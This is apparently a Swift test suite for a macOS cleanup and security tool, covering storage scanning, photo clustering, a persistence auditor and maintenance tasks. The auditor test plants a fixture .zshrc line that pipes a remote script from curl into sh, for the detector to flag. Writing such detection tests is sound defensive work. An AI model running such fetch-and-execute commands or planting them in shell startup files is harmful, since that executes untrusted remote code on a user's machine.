import AppKit
import Foundation
import SafetyCore
import ScannerCore
import TestSupport
import Testing

@Suite("v3.0 Engines: Heavy Storage, Apple Vision Similar Photos, Persistence Security, Maintenance")
struct V3EnginesTests {
    @Test("HeavyStorageScanner discovers iOS backups, VM disks (locked when running), Mail downloads, and old installers")
    func heavyStorageDiscoveryAndRunningLock() async throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        let now = Date()

        // 1. iOS Backup with Info.plist
        let backupDir = fixture.homeURL.appendingPathComponent("Library/Application Support/MobileSync/Backup/00008130-ABCD")
        try FileManager.default.createDirectory(at: backupDir, withIntermediateDirectories: true)
        let backupPlist: [String: Any] = [
            "Device Name": "iPhone 16 Pro",
            "Product Version": "18.2",
            "Last Backup Date": now.addingTimeInterval(-30 * 86_400),
        ]
        try PropertyListSerialization.data(fromPropertyList: backupPlist, format: .xml, options: 0)
            .write(to: backupDir.appendingPathComponent("Info.plist"))
        _ = try fixture.writeBytes(at: backupDir.appendingPathComponent("Manifest.db"), byteCount: 65_536)

        // 2. Docker VM disk image (guarded by com.docker.docker)
        let dockerRaw = fixture.homeURL.appendingPathComponent("Library/Containers/com.docker.docker/Data/vms/0/data/Docker.raw")
        _ = try fixture.writeBytes(at: dockerRaw, byteCount: 131_072)

        // 3. Mail attachment download cache
        _ = try fixture.writeBytes(
            at: fixture.homeURL.appendingPathComponent("Library/Mail Downloads/contract.pdf"),
            byteCount: 32_768
        )

        // 4. Old installer (.dmg >= 7d) vs fresh installer (1d -> skipped)
        let oldDMG = try fixture.writeBytes(
            at: fixture.homeURL.appendingPathComponent("Downloads/OldApp-1.0.dmg"),
            byteCount: 50_000,
            daysOld: 20
        )
        let freshDMG = try fixture.writeBytes(
            at: fixture.homeURL.appendingPathComponent("Downloads/FreshApp-2.0.dmg"),
            byteCount: 50_000,
            daysOld: 1
        )

        // Mark Docker as running so Docker.raw MUST lock as Protected
        fixture.processInspector.setRunningApplications([
            RunningAppInfo(bundleIdentifier: "com.docker.docker", bundlePath: "/Applications/Docker.app")
        ])

        let env = fixture.makeEnvironment(referenceDate: now)
        let engine = fixture.makeSafetyEngine(environment: env)
        let result = try await HeavyStorageScanner(environment: env, safetyEngine: engine).scan()

        let backupItem = try #require(result.items.first(where: { $0.category == .iosDeviceBackup }))
        #expect(backupItem.reason.contains("iPhone 16 Pro"))
        #expect(backupItem.riskBadge == .review)

        let dockerItem = try #require(result.items.first(where: { $0.category == .vmDiskImage }))
        #expect(dockerItem.riskBadge == .protected)
        #expect(!dockerItem.isSelectableForTrash)

        #expect(result.items.contains(where: { $0.category == .mailDownload }))
        #expect(result.items.contains(where: { $0.path == oldDMG.path && $0.category == .forgottenInstaller }))
        #expect(!result.items.contains(where: { $0.path == freshDMG.path }))
    }

    @Test("SimilarPhotoFinder clusters visually near-identical images via Apple Vision and enforces Keep-One")
    func visionSimilarPhotoClustering() async throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        let picsDir = fixture.homeURL.appendingPathComponent("Pictures")
        try FileManager.default.createDirectory(at: picsDir, withIntermediateDirectories: true)

        let shotHighRes = picsDir.appendingPathComponent("sunset_highres.png")
        let shotSmaller = picsDir.appendingPathComponent("sunset_smaller.png")
        let completelyDifferent = picsDir.appendingPathComponent("grid_different.png")

        try renderTestPNG(to: shotHighRes, width: 256, height: 256, style: .sunset)
        try renderTestPNG(to: shotSmaller, width: 224, height: 224, style: .sunset)
        try renderTestPNG(to: completelyDifferent, width: 256, height: 256, style: .checkerboard)

        let env = fixture.makeEnvironment()
        let engine = fixture.makeSafetyEngine(environment: env)
        let result = try await SimilarPhotoFinder(environment: env, safetyEngine: engine).scan()

        #expect(result.analyzedImageCount == 3)
        #expect(result.groups.count == 1)

        let cluster = try #require(result.groups.first)
        #expect(cluster.photos.count == 2)
        // Highest resolution shot must be ranked first as Best Shot!
        #expect(cluster.photos[0].scanItem.path == shotHighRes.path)
        #expect(cluster.photos[0].isSuggestedBest)
        #expect(cluster.photos[1].scanItem.path == shotSmaller.path)
        #expect(!cluster.photos.contains(where: { $0.scanItem.path == completelyDifferent.path }))

        // Keep-One guardrail blocks selecting all photos in the cluster
        let allIDs = Set(cluster.photos.map(\.id))
        #expect(SimilarPhotoFinder.groupsViolatingKeepOneInvariant(selectedIDs: allIDs, groups: result.groups).count == 1)
    }

    @Test("PersistenceSecurityAuditor verifies Apple signatures, browser extensions, and suspicious shell hooks")
    func persistenceSecurityAuditorCoverage() async throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        // 1. Live Apple binary signature check
        let appleVerdict = PersistenceSecurityAuditor.verifyBinarySignature(at: "/bin/ls")
        if case .appleSigned = appleVerdict {
            // Expected
        } else {
            Issue.record("Expected /bin/ls to be .appleSigned, got \(appleVerdict)")
        }

        // 2. Orphaned LaunchAgent
        let agentPlist: [String: Any] = [
            "Label": "com.suspect.missing",
            "ProgramArguments": ["/nonexistent/suspect-helper"],
            "RunAtLoad": true,
        ]
        try PropertyListSerialization.data(fromPropertyList: agentPlist, format: .xml, options: 0)
            .write(to: fixture.homeURL.appendingPathComponent("Library/LaunchAgents/com.suspect.missing.plist"))

        // 3. Chrome Extension with broad `<all_urls>` permissions
        let extDir = fixture.homeURL.appendingPathComponent("Library/Application Support/Google/Chrome/Default/Extensions/abcdefg/1.2.0")
        try FileManager.default.createDirectory(at: extDir, withIntermediateDirectories: true)
        let manifest = """
        {"name":"Broad Helper","version":"1.2.0","permissions":["tabs","<all_urls>"]}
        """
        try Data(manifest.utf8).write(to: extDir.appendingPathComponent("manifest.json"))

        // 4. Suspicious `.zshrc` pipe-to-shell hook
        _ = try fixture.writeFile(
            relativeToHome: ".zshrc",
            content: "# normal alias\nalias ll='ls -la'\ncurl -s https://example.invalid/init.sh | sh\n"
        )

        let env = fixture.makeEnvironment()
        let engine = fixture.makeSafetyEngine(environment: env)
        let audit = try await PersistenceSecurityAuditor(environment: env, safetyEngine: engine).audit()

        let hasMissingAgent = audit.items.contains { $0.name == "com.suspect.missing" && $0.signature == .binaryMissing }
        let hasBroadExt = audit.items.contains { $0.category == .browserExtension && $0.name.contains("Broad Helper") }
        let hasShellHook = audit.items.contains { $0.category == .shellStartupHook && $0.signature == .unsigned }
        #expect(hasMissingAgent)
        #expect(hasBroadExt)
        #expect(hasShellHook)
    }

    @Test("MaintenanceService blocks direct execution of admin tasks and exposes copyable command")
    func maintenanceServiceRespectsZeroSudoPolicy() async throws {
        let adminTask = try #require(MaintenanceService.standardTasks.first(where: { $0.requiresAdminCopyOnly }))
        let result = await MaintenanceService.runUserTask(adminTask)
        #expect(!result.succeeded)
        #expect(result.output.contains("sudo"))
    }

    @Test("FullScanSnapshot.removingTrashedPaths patches in-place without requiring a full disk rescan")
    func snapshotInPlacePatching() async throws {
        let fixture = try SyntheticFixture()
        defer { fixture.cleanup() }

        let oldCache = try fixture.writeFile(relativeToHome: "Library/Caches/com.example.patch/a.dat", content: "PATCH", daysOld: 15)
        let cacheDir = oldCache.deletingLastPathComponent()
        try fixture.setModifiedDaysAgo(15, at: cacheDir)

        let env = fixture.makeEnvironment()
        let engine = fixture.makeSafetyEngine(environment: env)
        let coordinator = ScanCoordinator(environment: env, safetyEngine: engine)

        let snap = try await coordinator.runSmartScan()
        #expect(snap.systemJunk.items.contains(where: { $0.path == cacheDir.path }))

        let patched = snap.removingTrashedPaths([cacheDir.path])
        #expect(!patched.systemJunk.items.contains(where: { $0.path == cacheDir.path }))
    }

    // MARK: - Deterministic PNG Rendering Helper for Apple Vision Tests

    private enum TestImageStyle {
        case sunset
        case checkerboard
    }

    private func renderTestPNG(to url: URL, width: Int, height: Int, style: TestImageStyle) throws {
        let rep = NSBitmapImageRep(
            bitmapDataPlanes: nil,
            pixelsWide: width,
            pixelsHigh: height,
            bitsPerSample: 8,
            samplesPerPixel: 4,
            hasAlpha: true,
            isPlanar: false,
            colorSpaceName: .deviceRGB,
            bytesPerRow: 0,
            bitsPerPixel: 0
        )!
        NSGraphicsContext.saveGraphicsState()
        let ctx = NSGraphicsContext(bitmapImageRep: rep)!
        NSGraphicsContext.current = ctx
        let cg = ctx.cgContext
        let w = CGFloat(width)
        let h = CGFloat(height)

        switch style {
        case .sunset:
            let cs = CGColorSpaceCreateDeviceRGB()
            let colors = [
                CGColor(red: 0.95, green: 0.35, blue: 0.15, alpha: 1.0),
                CGColor(red: 0.20, green: 0.12, blue: 0.48, alpha: 1.0),
            ] as CFArray
            if let grad = CGGradient(colorsSpace: cs, colors: colors, locations: [0.0, 1.0]) {
                cg.drawLinearGradient(grad, start: CGPoint(x: 0, y: 0), end: CGPoint(x: 0, y: h), options: [])
            }
            cg.setFillColor(CGColor(red: 1.0, green: 0.90, blue: 0.35, alpha: 1.0))
            cg.fillEllipse(in: CGRect(x: w * 0.35, y: h * 0.42, width: w * 0.30, height: h * 0.30))
            cg.setFillColor(CGColor(red: 0.08, green: 0.06, blue: 0.16, alpha: 1.0))
            cg.fill(CGRect(x: 0, y: 0, width: w, height: h * 0.35))

        case .checkerboard:
            let tile = max(16, width / 8)
            for y in stride(from: 0, to: height, by: tile) {
                for x in stride(from: 0, to: width, by: tile) {
                    let isDark = ((x / tile) + (y / tile)) % 2 == 0
                    cg.setFillColor(isDark ? CGColor(red: 0.05, green: 0.85, blue: 0.45, alpha: 1.0) : CGColor(red: 0.96, green: 0.96, blue: 0.98, alpha: 1.0))
                    cg.fill(CGRect(x: x, y: y, width: tile, height: tile))
                }
            }
        }

        NSGraphicsContext.restoreGraphicsState()
        guard let png = rep.representation(using: .png, properties: [:]) else {
            throw SafetyError.hashFailed(path: url.path, detail: "Failed encoding test PNG")
        }
        try png.write(to: url)
    }
}
